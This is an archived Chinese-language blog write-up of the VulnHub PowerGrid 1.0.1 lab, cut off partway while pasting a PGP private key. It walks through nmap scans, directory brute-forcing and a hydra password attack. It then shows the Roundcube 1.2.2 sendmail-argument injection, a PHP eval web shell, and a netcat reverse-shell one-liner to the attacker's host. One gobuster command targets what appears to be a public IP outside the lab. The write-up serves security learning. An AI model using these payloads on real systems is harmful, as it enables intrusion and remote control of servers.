---
title: PowerGrid：1.0.1
author: grrchmy
blog_name: 白梦泽
blog_url: https://grrchmy.cn/
source_url: https://grrchmy.cn/2026/06/04/powergrid-1-0-1
published_at: '2026-06-04'
archived_at: '2026-12-29'
category: 99-uncategorized
tags: []
summary: 渗透靶机PowerGrid：1.0.1 靶机来自： PowerGrid： 1.0…
license: 版权归原作者所有
content_hash: sha256:d5f8ea4072560596a70e669cdf5d33b3fc39a4c6811ea51db7273599c61bd5a1
---

> **原文标题**：PowerGrid：1.0.1
> **作者 / 博客**：grrchmy（[白梦泽](https://grrchmy.cn/)）
> **原文链接**：<https://grrchmy.cn/2026/06/04/powergrid-1-0-1>
> **发布日期**：2026-06-04 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

![](./images/01.webp)

2026年6月4日2026年6月4日[靶场渗透](https://grrchmy.cn/category/%e9%9d%b6%e5%9c%ba%e6%b8%97%e9%80%8f/)

## 渗透靶机PowerGrid：1.0.1

靶机来自：[PowerGrid： 1.0.1 ~ VulnHub](https://www.vulnhub.com/entry/powergrid-101,485/)

靶机描述：

网络犯罪分子已经接管了整个欧洲的能源电网。作为安全部门的一员，你的任务是入侵他们的服务器，获取根访问权限，并在为时已晚之前阻止他们启动恶意软件。
我们从先前的情报中知道，这个组织有时会使用弱密码。我们建议你首先查看这个攻击向量——确保正确配置你的工具。我们没有时间可以浪费。
不幸的是，犯罪分子已经启动了一个3小时的倒计时。你能在他们部署恶意软件并销毁服务器上的证据之前及时进入他们的服务器吗？

## 前言

周一看完了B站up主”红队笔记“的靶机精讲：PowerGrid ，自己也想动手实操，顺便学习新知识。

## 部署靶机

下载的文件后缀是.ova,可以直接vmware开启

## nmap探测

### 先做主机发现：

```bash
sudo nmap -sn 主机ip/网段
```

使用`ip a`查询自己的网段：

![image-20260508111549586](./images/02.webp)

172.23.12.197/24

接下来进行主机存活探测：

```bash
sudo nmap -sn 172.23.12.197/24
192.168.102.197/24
```

![image-20260508112310054](./images/03.webp)

扫描到靶机，`172.23.12.134`

### 进一步收集信息

新建文件夹用于储存nmap扫描的结果：

```bash
mkdir nmap_output
```

先做端口和服务识别：

```bash
sudo nmap --min-rate 10000 -p- 172.23.12.134 -oA nmap_output/ports
```

以最低10000的速率进行扫描，指定`-p-`扫描全部端口，`-oA`结构全格式输出，保存在nmap_output/ports

![image-20260508113438419](./images/04.webp)

偏向红队的参数配置：

```bash
sudo nmap -sS -n -Pn -T2

time sudo nmap -sS -n -Pn -T2 --max-rate 2000 --max-retries 2 -p-  172.23.12.134 -oA nmap_output
```

`-sS`明确指定半开放扫描，前面的指令没有指定其实也是半开放扫描，加上参数对于结果的认知更加明确，`-n`告诉nmap不做dns解析，不尝试把ip地址反向解析成ip域名，优点是加快速率，避免对外部dns产生额外流量，减少噪音和异常告警源。已经知道目标存活`-Pn`不做存活探测,`T2`是nmap里面的时间模板，T2比T3要快。`--max-rate 2000`限制速率最大不超过2000，`--max-tries 2`重试次数，可以降低扫描压力，不会在一个端口磨蹭。

### 详细信息扫描

从截图的结果可知扫描到3个端口，三个服 务，接下来进行详细信息扫描

```bash
sudo nmap -sS -n -Pn -p 80,143,993,1 -sV -sC -O --reason 172.23.12.134 -oA nmap_output/ports
```

-sS半开放链接扫描，-n不做dns解析，-Pn不再探活，-p指定80，143，993开放的端口，-sV开启服务版本探测，会比单纯的猜测服务名更深入一步，nmap发起服务探针，读取banner和响应特征，来判断具体的服务和版本。-sC指定nmap 使用默认脚本分类进行扫描，对常见的服务进行轻量应用级枚举。-O对操作系统进行更详细的探测。这个时候最好给端口参数增加一个一般是关闭状态的端口，比如1是经常关闭的端口，这是-O探测操作系统存活的时候需要的条件，因为需要开放的端口和关闭的端口对比不同状态判断操作系统。–reason不是必须，但是能增加信息。-oA全量保存扫描信息。

![image-20260508161006271](./images/05.webp)

按渗透测试的逻辑扫一下UDP：

```bash
sudo nmap -sU --top-ports 100 172.23.12.134 -oA nmap_output/udp
```

-sU指定UDP协议进行扫描，`--top-ports 100`扫描100个常用的UDP端口

![image-20260508164454509](./images/06.webp)

进行漏洞脚本扫描：

```bash
sudo nmap --script=vuln -p80,143,993 172.23.12.134 -oA nmap_output/vuln
```

脚本目录实际上是很多漏洞的自动化扫描脚本。在红队场景不建议这样做，因为批量跑脚本会产生大量流量。

![image-20260508164433116](./images/07.webp)

整理一下信息：

漏洞脚本目录扫描这边没有暴露出特别有用的信息，常见的漏洞类型都提示没有找到，这里提示出images路径，显示有阿帕奇的服务。

端口扫描这里暴露了有http数据，整体上看是一个邮件服务器。

浏览器访问`172.23.12.134`

![image-20260508165730558](./images/08.webp)

网页只有一个倒计时和一些文字提醒信息，确保没有其他可用信息。

## 目录爆破

```bash
gobuster --help
```

看着帮助写命令。

![image-20260508170054823](./images/09.webp)

选择目录爆破:

```bash
gobuster dir --help
```

看着帮助写命令

```bash
gobuster dir -u http://172.23.12.134 -w /usr/share/wordlists/directory-list-2.3-medium.txt --useragent 'Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0' --db -x txt,php,rar,zip
```

`/usr/share/wordlists/directory-list-2.3-medium.txt`是一个中等大小的常用爆破字典，增加useragent在红队中是需要考虑的，useragent可以直接在浏览器终端copy

![image-20260508170619875](./images/10.webp)

`--db -x txt,php,rar,zip`参数，–db是`--discover-backup, --db`的缩写，增加扫描网站的备份，因为在这个页面看来不是任何公开的内容管理系统，是自己写的，怀疑可能有备份。`-x`对应`--extensions-file value, -X value`拓展文件，加上常用文件的后缀，这里需要仔细琢磨。

`/usr/share/wordlists/directory-list-2.3-medium.txt`可能不会存在，但是只要把`directory-list-2.3-medium.txt`下载下来，能让程序读取即可。

我这边实际放在：`/usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt`

```bash
gobuster dir -u http://172.23.12.134 -w /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt --useragent 'Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0' --db -x txt,php,rar,zip

gobuster dir -u http://39.96.29.218:8080 -w /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt --useragent 'Mozilla/5.0 (Linux; Android 6.0; Nexus 5 Build/MRA58N) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/146.0.0.0 Mobile Safari/537.36 Edg/146.0.0.0' --db -x txt,php,rar,zip,jsp,html,js
```

![image-20260508210809300](./images/11.webp)

爆破结束。/images只是储存图片的一个web服务，index是勒索网页。

`/zmail`路由值得一看：

![image-20260508210855209](./images/12.webp)

不知道密码，也不知道账号。接下来就是账号和密码爆破。

## 简单认证爆破-精讲

是一个简单认正。

咱们在网页上收集信息，就团队名称，存在的任务名称。

```bash
cat << 'RedteamNotes' >dict
```

这一步就是尽可能地收集信息：

```bash
power
powergrid
```

这两个是显然存在的，我们去网页上提取信息：

```bash
deez1
p48
all2
Cymru1
Hacking Team
Mateusz Rybczonec
```

只有这些是不够的，我们接下来需要进行规则变化生成更多的字典,你可以不做创建软链接这一步，这一步不是必须。

```bash
ln -s /usr/share/hashcat/reles/best64.rule ./
```

`best66.rule` 是最常用的66条规则，`./`表示创建在当前目录下。

如果提示`best66.rule`不存在，则替换为`best64.rule`，或者你可以直接去查看目录有没有这些rule.

利用规则生成新的字典：

```bash
hashcat --stdout dict -r best64.rule > dict.best64.txt
```

`--stdout`是标准化输出，`-r`是读取模式。

追加一下自己的小字典或者其它字典都是可以的，这边追加小字典`fasttrack.txt`

“`bash]
cat /usr/share/wordlists/fasttrack.txt >> dict.best64.txt

````
![image-20260509102307496](https://grrchmy.cn/wp-content/uploads/2026/12/image-20260509102307496.png)

追加之后字条来到了955条，这里本质就是赌概论，可以继续追加词条，可以去rockyou里面找和power,grid相关的字条，忽略大小写。

```bash
grep -iE 'power|grid|elec' rockyou.txt >> dict.best64.txt
````

```bash
┌──(kali㉿kali)-[~/Desktop]
└─$ wc -l dict.best64.txt
9258 dict.best64.txt
```

9000多，应该有重复的，去重：

```bash
awk '!senn[$0]++' dict.best64.txt >>wordlists
```

```bash
┌──(kali㉿kali)-[~/Desktop]
└─$ wc -l wordlists
9133 wordlists
```

还能接受。

进行爆破：

策略选择,要么说叫策略呢，所以你需要不停的调整的看还有多少时限，刷新一下，看还有98分钟，一个半小时多一点。当然，作为靶机，我们可以通过重置再次尝试继续等待爆破，因为每次尝试都要访问目标，所以我们也不再做目录的爆破了，看一下能否在简单认证上实现突破，这里是逼得我们必须采取自定义字典做取舍，做构建字典的思考过程，否则`rockyou`似乎也能行很著名很好用的字典，但是它(靶机)有3小时的时间限制，不做这种取舍有点太蛮力了，看到右上角资源的占用其实是很少的。
因为`hydra`它并不怎么消耗`kali`的资源，大部分时间还是在等待`http`的应答，这是典型的`io`受限任务，它不是算力受限，在线破解嘛，继续等待，还没有爆破出来，对于进度的观察，实际上是反思自己构建字典的策略，这个过程也是需要你去感受的，那比如说。

时长你不能接受，那么你再去调整时间参数，反正都是策略，我们还是先等一等，这里你觉得时间能够接受就等待，如果不能接受，要调整这些参数，当前的参数`-W`是主要影响速度的，如果你能觉得接受更快的速度就调整它

比如这里我结束等待，不去指定速度就会快，很多进程默认是16，也可以选择更快，这些是策略选择，如果你觉得调快了有可能被目标干掉，又没有后备的其他方式，那你就不要调整，你就等待，这几个变量参数的取舍加快，这样真实环境中的在线报告。

```bash
hydra -L dict -P wordlists 172.23.12.134 http-get /zmail -e nsr -W 1 -V #指定-W 表示

time hydra -L dict -P wordlists 172.23.12.134 http-get /zmail -e nsr -W 1

time hydra -L dict -P wordlists 172.23.12.134 http-get /zmail -e nsr
```

![image-20260509105041626](./images/13.webp)

这里出现了绿色字体，表明爆出用户名和密码了，我们结束爆破，拿着密码和账户去登录。

## 得到密码

```bash
[80][http-get] host: 172.23.12.134   login: p48   password: electrico
```

![image-20260509105253071](./images/14.webp)

是一个邮件服务，还有一层密码和账户,是应用层认证

修改一下cookie或者其他手段,进行目录扫描：

```bash
gobuster dir -u http://172.23.12.134/zmail -w /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt --useragent 'Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0' --db -x txt,php,rar,zip -H 'Authorization:Basic cDQ4OmVsZWN0cmljbw==' -c 'roundcube_sessid=b5987bqm2mfdkn46uequk27lnm; roundcube_sessauth=LfZTcvIeqCzH1lzbHpenkuiXTM-1778217900'
```

`-H`指定认证，`-c`指定cookies

![image-20260509110532311](./images/15.webp)

得到一些路径：

![image-20260509111948092](./images/16.webp)

我们感兴趣的是

`/CHANGELOG` `/config`

在/CHANGELOG ，我们知道了实际使用的版本是1.2.2。

![image-20260509112111798](./images/17.webp)

知道版本之后，可以进行公开漏洞搜索，看看有没有公开漏洞利用：

```bash
searchsploit roundcube 1.2.2
```

![image-20260509112438056](./images/18.webp)

确实有一个REC漏洞，而且版本精确匹配,下载详细文件查看运用条件：

```bash
searchsploit roundcube -m 40892.txt
```

```bash
┌──(kali㉿kali)-[~/Desktop]
└─$ cat 40892.txt
Roundcube 1.2.2: Command Execution via Email
============================================
You can find the online version of the advisory here:
https://blog.ripstech.com/2016/roundcube-command-execution-via-email/

Found by Robin Peraglie with RIPS

Introduction
------------
Roundcube is a widely distributed open-source webmail software used by
many organizations and companies around the globe. The mirror on
SourceForge, for example, counts more than 260,000 downloads in the last
12 months which is only a small fraction of the actual users. Once
Roundcube is installed on a server, it provides a web interface for
authenticated users to send and receive emails with their web browser.

Affected Versions: 1.0.0 - 1.2.2

Requirements
------------
- Roundcube must be configured to use PHP's mail() function (by default)
- PHP's mail() function is configured to use sendmail (by default)
- PHP is configured to have safe_mode turned off (by default)
- An attacker must know or guess the absolute path of the webroot

Description
-----------
In Roundcube 1.2.2, and earlier, user-controlled input flows unsanitized
into the fifth argument of a call to PHP's built-in function mail()
which is documented as security critical. The problem is that the
invocation of the mail() function will cause PHP to execute the sendmail
program. The fifth argument allows to pass arguments to this execution
which allows a configuration of sendmail. Since sendmail offers the -X
option to log all mail traffic in a file, an attacker can abuse this
option and spawn a malicious PHP file in the webroot directory of the
attacked server. The following code lines trigger the vulnerability.

program/steps/mail/sendmail.inc
********************************************************************************
$from = rcube_utils::get_input_value('_from', rcube_utils::INPUT_POST,
true, $message_charset);
⋮
$sent = $RCMAIL->deliver_message($MAIL_MIME, $from, $mailto,$smtp_error,
$mailbody_file, $smtp_opts);
********************************************************************************

Here, the value of the POST parameter "_from" is fetched and Roundcube's
deliver_message() method is invoked with the value used as second
argument $from.

program/lib/Roundcube/rcube.php
********************************************************************************
public function deliver_message(&$message, $from, $mailto, &$error,
&$body_file = null, $options = null) {
    ⋮
    if (filter_var(ini_get('safe_mode'), FILTER_VALIDATE_BOOLEAN))
        $sent = mail($to, $subject, $msg_body, $header_str);
    else
        $sent = mail($to, $subject, $msg_body, $header_str, "-f$from");
********************************************************************************

This method will then pass the $from parameter to a call of the mail()
function. The idea is to pass a custom "from" header to the sendmail
program via the "-f" option.

Proof of Concept
----------------
When an email is sent with Roundcube, the HTTP request can be
intercepted and altered. Here, the "_from" parameter can be modified in
order to place a malicious PHP file on the system.

********************************************************************************
[email protected] -OQueueDirectory=/tmp -X/var/www/html/rce.php
********************************************************************************

This allows an attacker to spawn a shell file "rce.php" in the web root
directory with the contents of the "_subject" parameter that can contain
PHP code. After performing the request, a file with the following
content is created:

********************************************************************************
04731 >>> Recipient names must be specified
04731 <<< To: squinty@localhost
04731 <<< Subject: <?php phpinfo(); ?>
04731 <<< X-PHP-Originating-Script: 1000:rcube.php
04731 <<< MIME-Version: 1.0
04731 <<< Content-Type: text/plain; charset=US-ASCII;
04731 <<<  format=flowed
04731 <<< Content-Transfer-Encoding: 7bit
04731 <<< Date: So, 20 Nov 2016 04:02:52 +0100
04731 <<< From: [email protected] -OQueueDirectory=/tmp
04731 <<<  -X/var/www/html/rce.php
04731 <<< Message-ID: <390a0c6379024872a7f0310cdea24900@localhost>
04731 <<< X-Sender: [email protected] -OQueueDirectory=/tmp
04731 <<<  -X/var/www/html/rce.php
04731 <<< User-Agent: Roundcube Webmail/1.2.2
04731 <<<
04731 <<< Funny e-mail message
04731 <<< [EOF]
********************************************************************************

Since the email data is unencoded, the subject parameter will be
reflected in plaintext which allows the injection of PHP tags into the
shell file.

Time Line
---------
* 2016/11/21: First contact with vendor
* 2016/11/28: Vendor agrees to coordinated disclosure
* 2016/11/28: Vendor releases updated version Roundcube 1.2.3
```

基本信息探测完成。这个CVE运用条件是发邮件的时候才能用，所有我们得搞定应用端的认证。

大胆猜测，网站管理喜欢用同一套密码（即hydra爆破出来的密码和账户）

![image-20260509105409029](./images/19.webp)

查看`About`详情页：

![image-20260509162744714](./images/20.webp)

确实和我们探测得到的版本一致。

## 邮件分析

看到有邮件:

```bash
Listen carefully. We are close to our attack date. Nothing is going to stop us now. Our malware is heavily planted in each power grid across Europe. All it takes is a signal from this server after the timer has stopped, and nothing is going to stop that now. For information, I have setup a backup server located on the same network - you shouldn't need to access it for now, but if you do, scan for its local IP and use the SSH key encrypted below (it is encrypted with your GPG key, by the way). The backup server has root access to this main server - if you need to make any backups, I will leave it for you to work out how. I haven't got time to explain - we are too close to launching our hack.

-----BEGIN PGP MESSAGE-----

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
RO1va5L9lriZ1vmP37FxIwsrCVVcNrPJxWydvw==
=fPY9
-----END PGP MESSAGE-----
```

```bash
仔细听。我们接近攻击日期了。现在没有什么能阻止我们。我们的恶意软件已经在整个欧洲的每个电网中大量植入。只需要在计时器停止后从这台服务器发送一个信号，现在没有任何东西能阻止它。供参考，我已经在同一网络上设置了一个备用服务器——你现在应该不需要访问它，但如果需要，扫描它的本地IP并使用下面加密的SSH密钥（顺便说一下，它是用你的GPG密钥加密的）。备用服务器拥有对这台主服务器的根访问权限——如果你需要做任何备份，我会留给你去搞定。我没时间解释——我们离启动攻击太近了。
```

给了一个加密的ssh密钥。

## REC反弹shell

运用搜素的到的CVE，利用该漏洞是在进写邮件的时候，由于邮件数据未做编码处理，邮件主题参数会以明文形式写入文件，所以在主题一栏目写入一句话木马,邮件内容随意，记得抓包。

```php
<?php @eval($_POST['cmd']); ?>
```

![image-20260509163333124](./images/21.webp)

![image-20260509163934141](./images/22.webp)

找到`_from=`处，修改此处，一开始发送的对象邮箱，我这边弄的是`[email protected]`

所以payload:

```bash
[email protected] -OQueueDirectory=/tmp -X/var/www/html/shell.php
```

记得url编码一下：

![image-20260509165846098](./images/23.webp)

![image-20260509165836864](./images/24.webp)

**当然这里也可以现有的`CVE`脚本!!!!**

浏览器测试shell,测试无误:

![image-20260509221321614](./images/25.webp)

接下来反弹shell,反弹shell的语句不止一个，我们用`reverse shell cheat sheet`

[Reverse Shell Cheat Sheet | pentestmonkey](https://pentestmonkey.net/cheat-sheet/shells/reverse-shell-cheat-sheet)

```bash
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 172.23.12.197 443 >/tmp/f
```

我的`kali`地址是`172.23.12.197`,然后我设置监听在`443`端口

如果直接在网页`/shell.php?cmd=rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 172.23.12.197 443 >/tmp/f`

会被过滤，所以这里需要我们进行`url`编码：

```bash
rm+%2ftmp%2ff%3bmkfifo+%2ftmp%2ff%3bcat+%2ftmp%2ff%7c%2fbin%2fsh+-i+2%3e%261%7cnc+172.23.12.197+443+%3e%2ftmp%2ff
```

提前开启监听：

```bash
nc -lnvp 443
```

`/rec.php?cmd=rm+%2ftmp%2ff%3bmkfifo+%2ftmp%2ff%3bcat+%2ftmp%2ff%7c%2fbin%2fsh+-i+2%3e%261%7cnc+172.23.12.197+443+%3e%2ftmp%2ff`

![image-20260509221522495](./images/26.webp)

![image-20260509221534187](./images/27.webp)

成功反弹shell:

![image-20260509221620318](./images/28.webp)

```bash
python -c 'import pty;pty.spawn("/bin/bash")'
```

输入这个提升交互性：

![image-20260509221805283](./images/29.webp)

找到一个flag:

![image-20260509221930982](./images/30.webp)

```bash
www-data@powergrid:/var/www$ cat flag1.txt
cat flag1.txt
fbd5cd83c33d2022ce012d1a306c27ae

Well done getting flag 1. Are you any good at pivoting?
```

接下来查看一下有shell权限的用户：

```bash
www-data@powergrid:/var/www$ cat /etc/passwd | grep -v nologin
cat /etc/passwd | grep -v nologin
root:x:0:0:root:/root:/bin/bash
sync:x:4:65534:sync:/bin:/bin/sync
mysql:x:107:115:MySQL Server,,,:/nonexistent:/bin/false
p48:x:1001:1001::/home/p48:/bin/bash
```

看到p48，那会不会p48的登录密码还是electco,姑且值得怀疑。

![image-20260509222405278](./images/31.webp)

没错，看来这个黑客的持久化方式还是很统一的。

```bash
p48@powergrid:/var/www$ cd /home
cd /home
p48@powergrid:/home$ ls -la
ls -la
total 20
drwxr-xr-x  5 root  root  4096 May 19  2020 .
drwxr-xr-x 18 root  root  4096 May 19  2020 ..
drwx------  2 all2  all2  4096 May 19  2020 all2
drwx------  2 deez1 deez1 4096 May 19  2020 deez1
drwx------  5 p48   p48   4096 May 19  2020 p48
p48@powergrid:/home$ cd p48
cd p48
p48@powergrid:~$ ls -la
ls -la
total 32
drwx------ 5 p48  p48  4096 May 19  2020 .
drwxr-xr-x 5 root root 4096 May 19  2020 ..
lrwxrwxrwx 1 p48  p48     9 May 19  2020 .bash_history -> /dev/null
drwx------ 3 p48  p48  4096 May 19  2020 .gnupg
drwx------ 3 p48  p48  4096 May  9 15:09 mail
-rw-r--r-- 1 p48  p48  6744 May 19  2020 privkey.gpg
drwx------ 2 p48  p48  4096 May 19  2020 .ssh
-rw------- 1 p48  p48  3652 May 19  2020 .viminfo
p48@powergrid:~$ cat .ssh
cat .ssh
cat: .ssh: Is a directory
p48@powergrid:~$ cd .ssh
cd .ssh
p48@powergrid:~/.ssh$ ls -liah
ls -liah
total 12K
672026 drwx------ 2 p48 p48 4.0K May 19  2020 .
655370 drwx------ 5 p48 p48 4.0K May 19  2020 ..
672099 -rw-r--r-- 1 p48 p48  222 May 19  2020 known_hosts
```

进入了`/home`目录，进入p48的家目录，看到有`.ssh`和`privkey.gpg`，这里`privkey.gpg`也是一个密钥。

上文的邮件当中提到黑客给了加密的ssh密钥。既然有密钥，那姑且试试，cat privkey.gpg，保存到kali里面：

```bash
-----BEGIN PGP PRIVATE KEY BLOCK-----

lQdGBF7EMI8BEACkkD/7Trad64+JxRNQSrFt1fuOk/nmTO+jvzOjaL9krMgPMH+M
74t8StzUN0dySOXZcPvYFuZcdbX7Tbpns4ib/w5KDoWxGlGzKQf9NDwn9aMaWErp
ZZhLgehNSee79oUUC/s86e7896lmFDM9uVvcEucSrlPF1KRYsDDIETjfpAHtSZI5
